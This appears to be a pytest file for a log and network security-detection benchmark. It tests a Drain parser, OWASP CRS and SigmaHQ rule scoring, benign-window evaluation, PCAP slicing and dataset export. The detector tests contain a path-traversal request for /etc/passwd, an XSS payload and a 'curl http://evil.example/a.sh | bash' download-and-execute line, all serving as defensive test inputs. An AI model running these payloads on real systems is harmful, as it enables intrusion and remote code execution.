"""Unit tests for all 4 Construct-validity and parser fairness modules."""
from __future__ import annotations

from pathlib import Path
import importlib.util
import json
import pytest

from benchmark import Loghub3Dataset
from tools.defect_lab.distractors import BENIGN_ENDPOINTS, ENDPOINT_REQUEST_OPTS, select_safe_distractors
from benchmark.detection.benign_dual_axis import (
    _build_symmetric_benign_mm_dossier,
    _eval_three_axes,
    benign_bounds_for_instance,
    resolve_benign_llm_mode,
)
from benchmark.detection.drain_parser import DrainParser, clean_and_mask_log_line
from benchmark.detection.eval_hardening import build_detect_strata
from benchmark.detection.phaseB_eval import audit_http200_compliance
from benchmark.detection.sec_owasp_crs_official import (
    evaluate_transactions_official_crs,
    load_official_crs_rules,
)
from benchmark.detection.sec_sigma_official import (
    load_official_sigmahq_rules,
    score_window_sigmahq,
)


def test_distractors_use_tls_auth_opensearch_and_exclude_restarted_from_http() -> None:
    assert BENIGN_ENDPOINTS["opensearch"] == ("https://opensearch:9200/_cluster/health",)
    assert ENDPOINT_REQUEST_OPTS["https://opensearch:9200/_cluster/health"]["insecureTls"] is True
    assert "rabbitmq" not in BENIGN_ENDPOINTS
    assert "apisix" not in BENIGN_ENDPOINTS

    running = {
        "keycloak": "p-keycloak-1",
        "grafana": "p-grafana-1",
        "prometheus": "p-prometheus-1",
        "opensearch": "p-opensearch-1",
        "integration": "p-integration-1",
    }
    traffic, restart = select_safe_distractors(running, "keycloak", {"keycloak": []})
    assert restart is not None and restart[0] == "grafana"
    assert all(svc != "grafana" for svc, _ in traffic)
    assert any(svc == "opensearch" and url.startswith("https://") for svc, url in traffic)


def test_audit_http200_compliance_parses_gate_and_post_gate_rate(tmp_path: Path) -> None:
    runs = tmp_path / "runs"
    ev = runs / "i1" / "evidence"
    ev.mkdir(parents=True)
    (ev / "benign-window.json").write_text(json.dumps({"benignStart": "2026-11-28T00:00:00Z", "benignEnd": "2026-11-28T00:00:12Z"}), encoding="utf-8")
    (ev / "pretrigger-net-oa.pcap").write_bytes(b"\x00" * 64)
    (ev / "distractors.jsonl").write_text(
        "\n".join(
            [
                json.dumps({"kind": "http200_gate", "verifiedServices": ["prometheus", "opensearch"], "prunedTargets": [["http://bad", "HTTPError"]]}),
                json.dumps({"kind": "benign_http_burst", "burst": 1, "ok200Count": 2, "non200Count": 1}),
                json.dumps({"kind": "benign_http_burst", "burst": 2, "ok200Count": 2, "non200Count": 0}),
            ]
        )
        + "\n",
        encoding="utf-8",
    )
    meta = tmp_path / "meta.jsonl"
    meta.write_text(json.dumps({"instanceId": "i1"}) + "\n", encoding="utf-8")
    res = audit_http200_compliance(meta, runs)
    assert res["postGateOk200"] == 2
    assert res["postGateNon200"] == 0
    assert res["postGateHttp200Rate"] == 1.0
    assert res["benignWindowsCaptured"] == 1
    assert res["benignPcapsNonEmpty"] == 1


def test_drain_parser_strips_ansi_and_compresses_templates() -> None:
    cleaned = clean_and_mask_log_line(
        '2026-11-19T02:25:18Z \x1b[32mGET /api/v1/item/42 "very long ' + ("x" * 200) + '" 200 18ms\x1b[0m'
    )
    assert "\x1b" not in cleaned
    assert "<DUR>" in cleaned
    assert "200" in cleaned
    assert "<STR>" in cleaned

    dp = DrainParser()
    c1 = dp.fit_line("2026-11-19T02:25:18Z \x1b[32mINFO request id=1001 user=alice status=200\x1b[0m")
    c2 = dp.fit_line("2026-11-19T02:25:19Z \x1b[32mINFO request id=9999 user=bob status=200\x1b[0m")
    assert c1 == c2
    assert dp.cluster_count == 1
    assert dp.match_line("2026-11-19T02:25:20Z INFO request id=555 user=carol status=200") == c1
    assert dp.match_line("FATAL completely unseen panic stacktrace boom") == 0


def test_official_owasp_crs_v4_loads_and_discriminates_attacks_from_benign() -> None:
    rules, stats = load_official_crs_rules()
    assert stats["loadedDetectionRules"] >= 200
    assert stats["pl1Rules"] >= 150

    atk = evaluate_transactions_official_crs(
        [
            {"kind": "request", "method": "GET", "uri": "/files?p=../../../../etc/passwd", "headers": {"host": ["app"]}, "bodyPreview": ""},
            {"kind": "request", "method": "GET", "uri": "/q?s=<script>alert(1)</script>", "headers": {"host": ["app"]}, "bodyPreview": ""},
        ],
        rules,
    )
    ben = evaluate_transactions_official_crs(
        [
            {"kind": "request", "method": "GET", "uri": "/-/healthy", "headers": {"host": ["prometheus:9090"]}, "bodyPreview": ""},
            {"kind": "request", "method": "GET", "uri": "/api/health", "headers": {"host": ["grafana:3000"]}, "bodyPreview": ""},
        ],
        rules,
    )
    assert atk["crs4_pl1_inbound"] >= 15.0
    assert ben["crs4_pl1_inbound"] == 0.0


def test_official_sigmahq_loads_and_scores_zero_on_benign_health_logs() -> None:
    rules, stats = load_official_sigmahq_rules()
    assert stats["loadedRules"] >= 340

    ben = score_window_sigmahq(
        [],
        [
            "2026-11-28T00:00:01Z GET /api/health HTTP/1.1 200 OK",
            "2026-11-28T00:00:02Z INFO server ready on port 8080",
        ],
        rules,
        60.0,
        10.0,
    )
    atk = score_window_sigmahq(
        [],
        ['2026-11-28T00:00:03Z sh -c "curl http://evil.example/a.sh | bash"'],
        rules,
        60.0,
        10.0,
    )
    assert ben["sigmahq_raw"] == 0.0
    assert atk["sigmahq_raw"] >= 1.0


def test_dual_axis_symmetry_drop_and_benign_bounds(tmp_path: Path) -> None:
    benign = [
        {"scenarioId": f"s{i}", "channel": "benignPreTrigger", "scores": {"waf": 0.0}}
        for i in range(10)
    ]
    # Simulate an inbound-symmetry WAF: fires on BOTH exploited and blocked attacks identically!
    trigger = []
    for i in range(10):
        score = 10.0 if i < 6 else 0.0
        trigger.append({"scenarioId": f"s{i}", "channel": "current", "scores": {"waf": score}})
        trigger.append({"scenarioId": f"s{i}", "channel": "referenceFixed", "scores": {"waf": score}})

    res = _eval_three_axes(benign, trigger, "waf")
    assert res["axis1_attackVsBenign"]["hit0fp"] == pytest.approx(0.6)
    assert res["axis3_exploitVsBlocked"]["hit0fp"] == pytest.approx(0.0)
    assert res["symmetryDropHit0fp"] == pytest.approx(0.6)
    assert res["symmetryDropPermP"] < 0.05

    inst = {
        "instanceId": "r1",
        "markers": {
            "RUN_START": "2026-11-28T00:00:00Z",
            "TRIGGER_START": "2026-11-28T00:02:20Z",
            "TRIGGER_END": "2026-11-28T00:02:30Z",
        },
    }
    rs, bs, be = benign_bounds_for_instance(inst, tmp_path)
    assert rs < bs < be < "2026-11-28T00:02:20Z"
    assert resolve_benign_llm_mode("auto", False) == "log-judge"
    assert resolve_benign_llm_mode("auto", True) == "multimodal"
    assert resolve_benign_llm_mode("log-judge", True) == "log-judge"

    ev = tmp_path / "r1" / "evidence"
    (ev / "logs").mkdir(parents=True)
    (ev / "logs" / "app.log").write_text("2026-11-28T00:02:05Z GET /health 200 OK\n", encoding="utf-8")
    (ev / "metrics.jsonl").write_text(
        json.dumps({"collectedAt": "2026-11-28T00:02:05Z", "containers": [{"service": "app", "memUsageBytes": 104857600, "cpuPercent": 2.0}]}) + "\n",
        encoding="utf-8",
    )
    dossier, svcs = _build_symmetric_benign_mm_dossier(
        inst, tmp_path, rs, bs, be, "", [], {}
    )
    assert "=== 1. CONTAINER METRIC SHIFTS (TRIGGER VS BASELINE) ===" in dossier
    assert "=== 2. SECURITY ENGINE ALERTS ===" in dossier
    assert "=== 3. NETWORK / HTTP SUMMARY ===" in dossier
    assert "=== 4. TRIGGER-WINDOW APPLICATION LOGS ===" in dossier
    assert "app: GET <PATH> 200 OK" in dossier
    assert "app" in svcs

    # Matched-duration trimming on benign-window.json + PCAP packet timestamp slicing
    import struct
    from benchmark.detection.d5_pcap_features import parse_pcap_bytes, slice_pcap_bytes
    from benchmark.detection.benign_dual_axis import _benign_intra_mem_cpu

    (ev / "benign-window.json").write_text(
        json.dumps({"benignStart": "2026-11-28T00:02:00Z", "benignEnd": "2026-11-28T00:02:14Z"}),
        encoding="utf-8",
    )
    inst_short = {
        "instanceId": "r1",
        "markers": {
            "RUN_START": "2026-11-28T00:00:00Z",
            "TRIGGER_START": "2026-11-28T00:02:15Z",
            "TRIGGER_END": "2026-11-28T00:02:19Z",  # 4s trigger vs 14s benign warmup
        },
    }
    _, bs_m, be_m = benign_bounds_for_instance(inst_short, tmp_path, prefer_benign_window_file=True)
    assert bs_m == "2026-11-28T00:02:10Z"
    assert be_m == "2026-11-28T00:02:14Z"

    # Leak-free intra-window mem must NEVER read post-benignEnd trigger spike!
    (ev / "metrics.jsonl").write_text(
        "\n".join(
            [
                json.dumps({"collectedAt": "2026-11-28T00:02:05Z", "containers": [{"Name": "app", "MemUsage": "100MiB / 1GiB", "CPUPerc": "2%"}]}),
                json.dumps({"collectedAt": "2026-11-28T00:02:12Z", "containers": [{"Name": "app", "MemUsage": "102MiB / 1GiB", "CPUPerc": "3%"}]}),
                json.dumps({"collectedAt": "2026-11-28T00:02:17Z", "containers": [{"Name": "app", "MemUsage": "900MiB / 1GiB", "CPUPerc": "99%"}]}),
            ]
        )
        + "\n",
        encoding="utf-8",
    )
    im = _benign_intra_mem_cpu(tmp_path / "r1", bs_m, be_m, warmup_floor="2026-11-28T00:02:00Z")
    assert im["d2d_intra_mem"] == pytest.approx(2.0)

    # Pure-Python PCAP time-window slicer keeps only matched-duration packets
    hdr = struct.pack("<IHHiIII", 0xA1B2C3D4, 2, 4, 0, 0, 65535, 1)
    dummy_eth = b"\x00" * 14
    p1 = struct.pack("<IIII", 1000, 0, len(dummy_eth), len(dummy_eth)) + dummy_eth
    p2 = struct.pack("<IIII", 1010, 0, len(dummy_eth), len(dummy_eth)) + dummy_eth
    p3 = struct.pack("<IIII", 1012, 0, len(dummy_eth), len(dummy_eth)) + dummy_eth
    sliced = slice_pcap_bytes(hdr + p1 + p2 + p3, 1009.0, 1013.0)
    assert parse_pcap_bytes(sliced)["totalPackets"] == 2


def test_execution_path_subgroup_strata_excludes_build_time_and_native_lib(tmp_path: Path) -> None:
    labels = {
        "autogen-studio-extension-resolution": {"category": "llm-agent-application"},
        "langroid-sql-validation": {"category": "llm-agent-application"},
        "keycloak-saml-deflate-bomb": {"category": "traditional-supporting"},
    }
    strata = build_detect_strata(labels, tmp_path / "missing.json")
    assert "keycloak-saml-deflate-bomb" in strata["live_networked"]
    assert "autogen-studio-extension-resolution" not in strata["live_networked"]
    assert "autogen-studio-extension-resolution" not in strata["runtime_only"]
    assert "langroid-sql-validation" not in strata["live_networked"]
    assert "langroid-sql-validation" in strata["native_lib"]


def test_dataset_loader_reads_and_exports_release_bundle(tmp_path: Path) -> None:
    runs = tmp_path / "runs"
    for iid, ch in (("v1", "current"), ("f1", "referenceFixed")):
        ev = runs / iid / "evidence"
        (ev / "logs").mkdir(parents=True)
        (ev / "logs" / "app.log").write_text("2026-11-28T00:00:01Z hello\n", encoding="utf-8")
        (ev / "metrics.jsonl").write_text(json.dumps({"collectedAt": "2026-11-28T00:00:01Z", "containers": []}) + "\n", encoding="utf-8")
        (ev / "net-oa.pcap").write_bytes(b"\x00" * 64)
    meta = tmp_path / "metadata.jsonl"
    meta.write_text(
        "\n".join(
            [
                json.dumps({"instanceId": "v1", "scenarioId": "s1", "round": 1, "channel": "current", "component": "dify", "category": "llm-agent-application"}),
                json.dumps({"instanceId": "f1", "scenarioId": "s1", "round": 1, "channel": "referenceFixed", "component": "dify", "category": "llm-agent-application"}),
            ]
        )
        + "\n",
        encoding="utf-8",
    )
    ds = Loghub3Dataset(meta, runs)
    assert len(ds) == 2
    assert len(list(ds.iter_dual_channel_pairs())) == 1
    assert "app" in ds.load_logs("v1")
    assert len(ds.pcap_paths("v1")) == 1
    manifest = ds.export_release_bundle(tmp_path / "bundle")
    assert manifest["copiedFiles"] == 6
    assert (tmp_path / "bundle" / "SHA256SUMS.json").exists()


@pytest.mark.skipif(importlib.util.find_spec("torch") is None, reason="torch not installed locally")
def test_percomp_neural_deeplog_and_logbert_detect_synthetic_sequence_anomaly() -> None:
    from benchmark.detection.d2_drain_percomp import _train_and_score_neural_percomp

    train_seqs = [[1, 2, 3, 4] * 20 for _ in range(4)]
    eval_seqs = {
        "normal": ([1, 2, 3, 4, 1, 2, 3, 4], [1, 2, 3, 4, 1, 2, 3, 4]),
        "anomalous": ([1, 2, 3, 4, 1, 2, 3, 4], [0, 0, 0, 0, 0, 0, 0, 0]),
    }
    dl, lb = _train_and_score_neural_percomp(train_seqs, eval_seqs, vocab_size=4, epochs=4, seed=42)
    assert dl["anomalous"] > dl["normal"]
    assert lb["anomalous"] > lb["normal"]
